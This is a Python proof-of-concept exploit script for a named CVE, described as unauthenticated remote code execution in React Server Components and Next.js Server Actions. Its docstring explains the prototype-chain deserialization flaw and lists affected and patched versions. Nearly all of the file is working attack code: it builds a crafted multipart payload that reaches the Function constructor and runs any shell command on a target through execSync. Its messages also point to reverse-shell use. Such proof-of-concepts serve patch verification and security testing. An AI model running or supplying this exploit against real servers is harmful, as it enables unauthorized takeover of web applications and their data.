#!/usr/bin/env python3
"""
react2shell_rce.py

Proof-of-concept for CVE-2025-55182 ("React2Shell"), an unauthenticated
remote code execution vulnerability in React Server Components / Next.js
Server Actions (CVSS 10.0).

Affected:
    React    19.0.0-19.2.0
    Next.js  15.0.0-15.0.4, 15.1.0-15.1.8, 15.2.0-15.2.5, 16.0.0-16.0.6

Patched:
    React    >= 19.3.0
    Next.js  >= 15.0.5, >= 15.1.9, >= 15.2.6, >= 16.0.7

The vulnerability lives in the RSC "Flight" protocol's reply deserializer.
A crafted multipart body sent with a `Next-Action` header lets an attacker
walk the prototype chain (`$1:__proto__:then`, `$1:constructor:constructor`)
to reach the Function constructor, and get a string of their choosing
executed as code inside the Node.js process (here via
`process.mainModule.require('child_process').execSync`).

No valid Server Action needs to exist in the target app - a stock
`create-next-app` project with no custom code is exploitable, because the
bug is in the framework's request handling, not application logic.

See README.md for background, usage and legal notice.
"""

import argparse
import json
import sys

import requests


def build_field0(command: str) -> str:
    """Build the malicious multipart field '0' as valid JSON.

    The command is first escaped for the single-quoted JS string inside
    execSync('...'), then the whole _prefix value is JSON-encoded by
    json.dumps so the result is always well-formed regardless of quotes
    or backslashes in `command`.
    """
    js_escaped = command.replace("\\", "\\\\").replace("'", "\\'")
    prefix = f"process.mainModule.require('child_process').execSync('{js_escaped}');"

    payload = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then":"$B1337"}',
        "_response": {
            "_prefix": prefix,
            "_formData": {"get": "$1:constructor:constructor"},
        },
    }
    return json.dumps(payload)


def exploit(target: str, command: str, timeout: float) -> None:
    target = target.rstrip("/")
    files = {
        "0": (None, build_field0(command), "application/json"),
        "1": (None, '"$@0"'),
    }
    headers = {
        "Next-Action": "x",
        "Accept": "text/x-component",
    }

    print(f"[*] Target : {target}")
    print(f"[*] Command: {command}")
    print("[*] Sending payload...")

    try:
        r = requests.post(target, headers=headers, files=files, timeout=timeout)
        print(f"[*] HTTP {r.status_code}")
        print(r.text[:2000])
        print()
        print(
            "[!] A fast response (with an error digest) usually means the "
            "framework-level deserialization was reached but the injected "
            "command's own output/behavior determined what came back."
        )
    except requests.exceptions.ReadTimeout:
        print(
            f"[+] Request timed out after {timeout}s - this is the expected "
            "signal for a command that never exits on its own (e.g. an "
            "interactive reverse shell). The command was very likely "
            "executed; check your listener."
        )
    except requests.exceptions.RequestException as e:
        print(f"[-] Request failed: {e}")


def main() -> None:
    parser = argparse.ArgumentParser(
        description="CVE-2025-55182 (React2Shell) unauthenticated RCE PoC"
    )
    parser.add_argument("target", help="Target base URL, e.g. http://target:3000")
    parser.add_argument(
        "command",
        nargs="?",
        default="id",
        help="Shell command to execute on the target (default: id)",
    )
    parser.add_argument(
        "-t",
        "--timeout",
        type=float,
        default=8,
        help="HTTP request timeout in seconds (default: 8)",
    )
    args = parser.parse_args()

    exploit(args.target, args.command, args.timeout)


if __name__ == "__main__":
    main()
